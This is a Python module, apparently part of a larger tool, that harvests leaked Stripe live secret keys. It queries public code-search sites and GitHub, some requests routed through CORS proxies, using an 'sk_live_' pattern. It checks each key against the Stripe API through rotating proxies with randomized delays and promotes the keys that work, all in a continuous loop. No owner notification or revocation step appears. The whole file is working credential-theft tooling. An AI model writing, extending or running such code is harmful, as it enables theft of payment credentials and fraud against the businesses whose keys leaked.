import asyncio
import logging
import random
import re

import config
import http_client
import keys
import proxy
import stripe_api

log = logging.getLogger("harvest")

RE = re.compile(r"sk_live_[0-9a-zA-Z]{16,64}")
SEEN: set[str] = set()
RUN = False
ROUND = 0
LAST = {"found": 0, "promoted": 0, "src": {}}

SRC = [
    "https://grep.app/api/search?q=sk_live_",
    "https://grep.app/api/search?q=sk_live_&page=2",
    "https://searchcode.com/api/codesearch_I/?q=sk_live_",
    "https://sourcegraph.com/.api/search/stream?q=sk_live_+count:100",
    "https://api.allorigins.win/raw?url=https://grep.app/api/search?q=sk_live_",
    "https://corsproxy.io/?https://grep.app/api/search?q=sk_live_",
    "https://r.jina.ai/https://grep.app/search?q=sk_live_",
    "https://r.jina.ai/https://github.com/search?q=sk_live_&type=code",
    "https://r.jina.ai/https://sourcegraph.com/search?q=sk_live_",
]


async def _hit(url: str) -> tuple[str, int, int]:
    px = await proxy.pick()
    if not px and not config.ALLOW_DIRECT:
        return url, 0, 0
    try:
        r = await http_client.get(url, proxy=px or None, timeout=25)
    except Exception:
        return url, 0, 0
    if r.status != 200 or not r.text:
        return url, r.status, 0
    n = 0
    for k in RE.findall(r.text):
        if k in SEEN:
            continue
        SEEN.add(k)
        await keys.add(k, 1)
        n += 1
    return url, r.status, n


async def light() -> int:
    found = 0
    for chunk in (SRC[:5], SRC[5:]):
        for url, st, n in await asyncio.gather(*(_hit(u) for u in chunk)):
            LAST["src"][url[:48]] = st
            found += n
        await asyncio.sleep(random.uniform(0.4, 1.0))
    LAST["found"] = found
    if found:
        log.info("light +%d", found)
    return found


async def deep(limit: int = 20) -> int:
    pool = keys.tier1()
    random.shuffle(pool)
    ok = 0
    for k in pool[:limit]:
        px = await proxy.pick()
        if not px and not config.ALLOW_DIRECT:
            break
        try:
            r = await stripe_api.auth(k, px or None)
        except Exception:
            continue
        if r.get("status") == 200:
            await keys.promote(k)
            ok += 1
        await asyncio.sleep(random.uniform(0.4, 0.9))
    await keys.wipe(100)
    LAST["promoted"] = ok
    return ok


async def bootstrap() -> None:
    if not config.SEED_KEYS:
        return
    n = 0
    for k in config.SEED_KEYS.split(","):
        k = k.strip()
        if k.startswith("sk_live_") and k not in SEEN:
            SEEN.add(k)
            await keys.add(k, 1)
            n += 1
    log.info("bootstrap %d", n)
    if n:
        await deep(n)


async def loop() -> None:
    global ROUND
    while True:
        if RUN:
            ROUND += 1
            try:
                await light()
                if ROUND % 3 == 0:
                    await deep()
            except Exception as e:
                log.warning("round %d: %s", ROUND, e)
        await asyncio.sleep(config.HARVEST_INTERVAL)


def start() -> None:
    global RUN
    RUN = True


def stop() -> None:
    global RUN
    RUN = False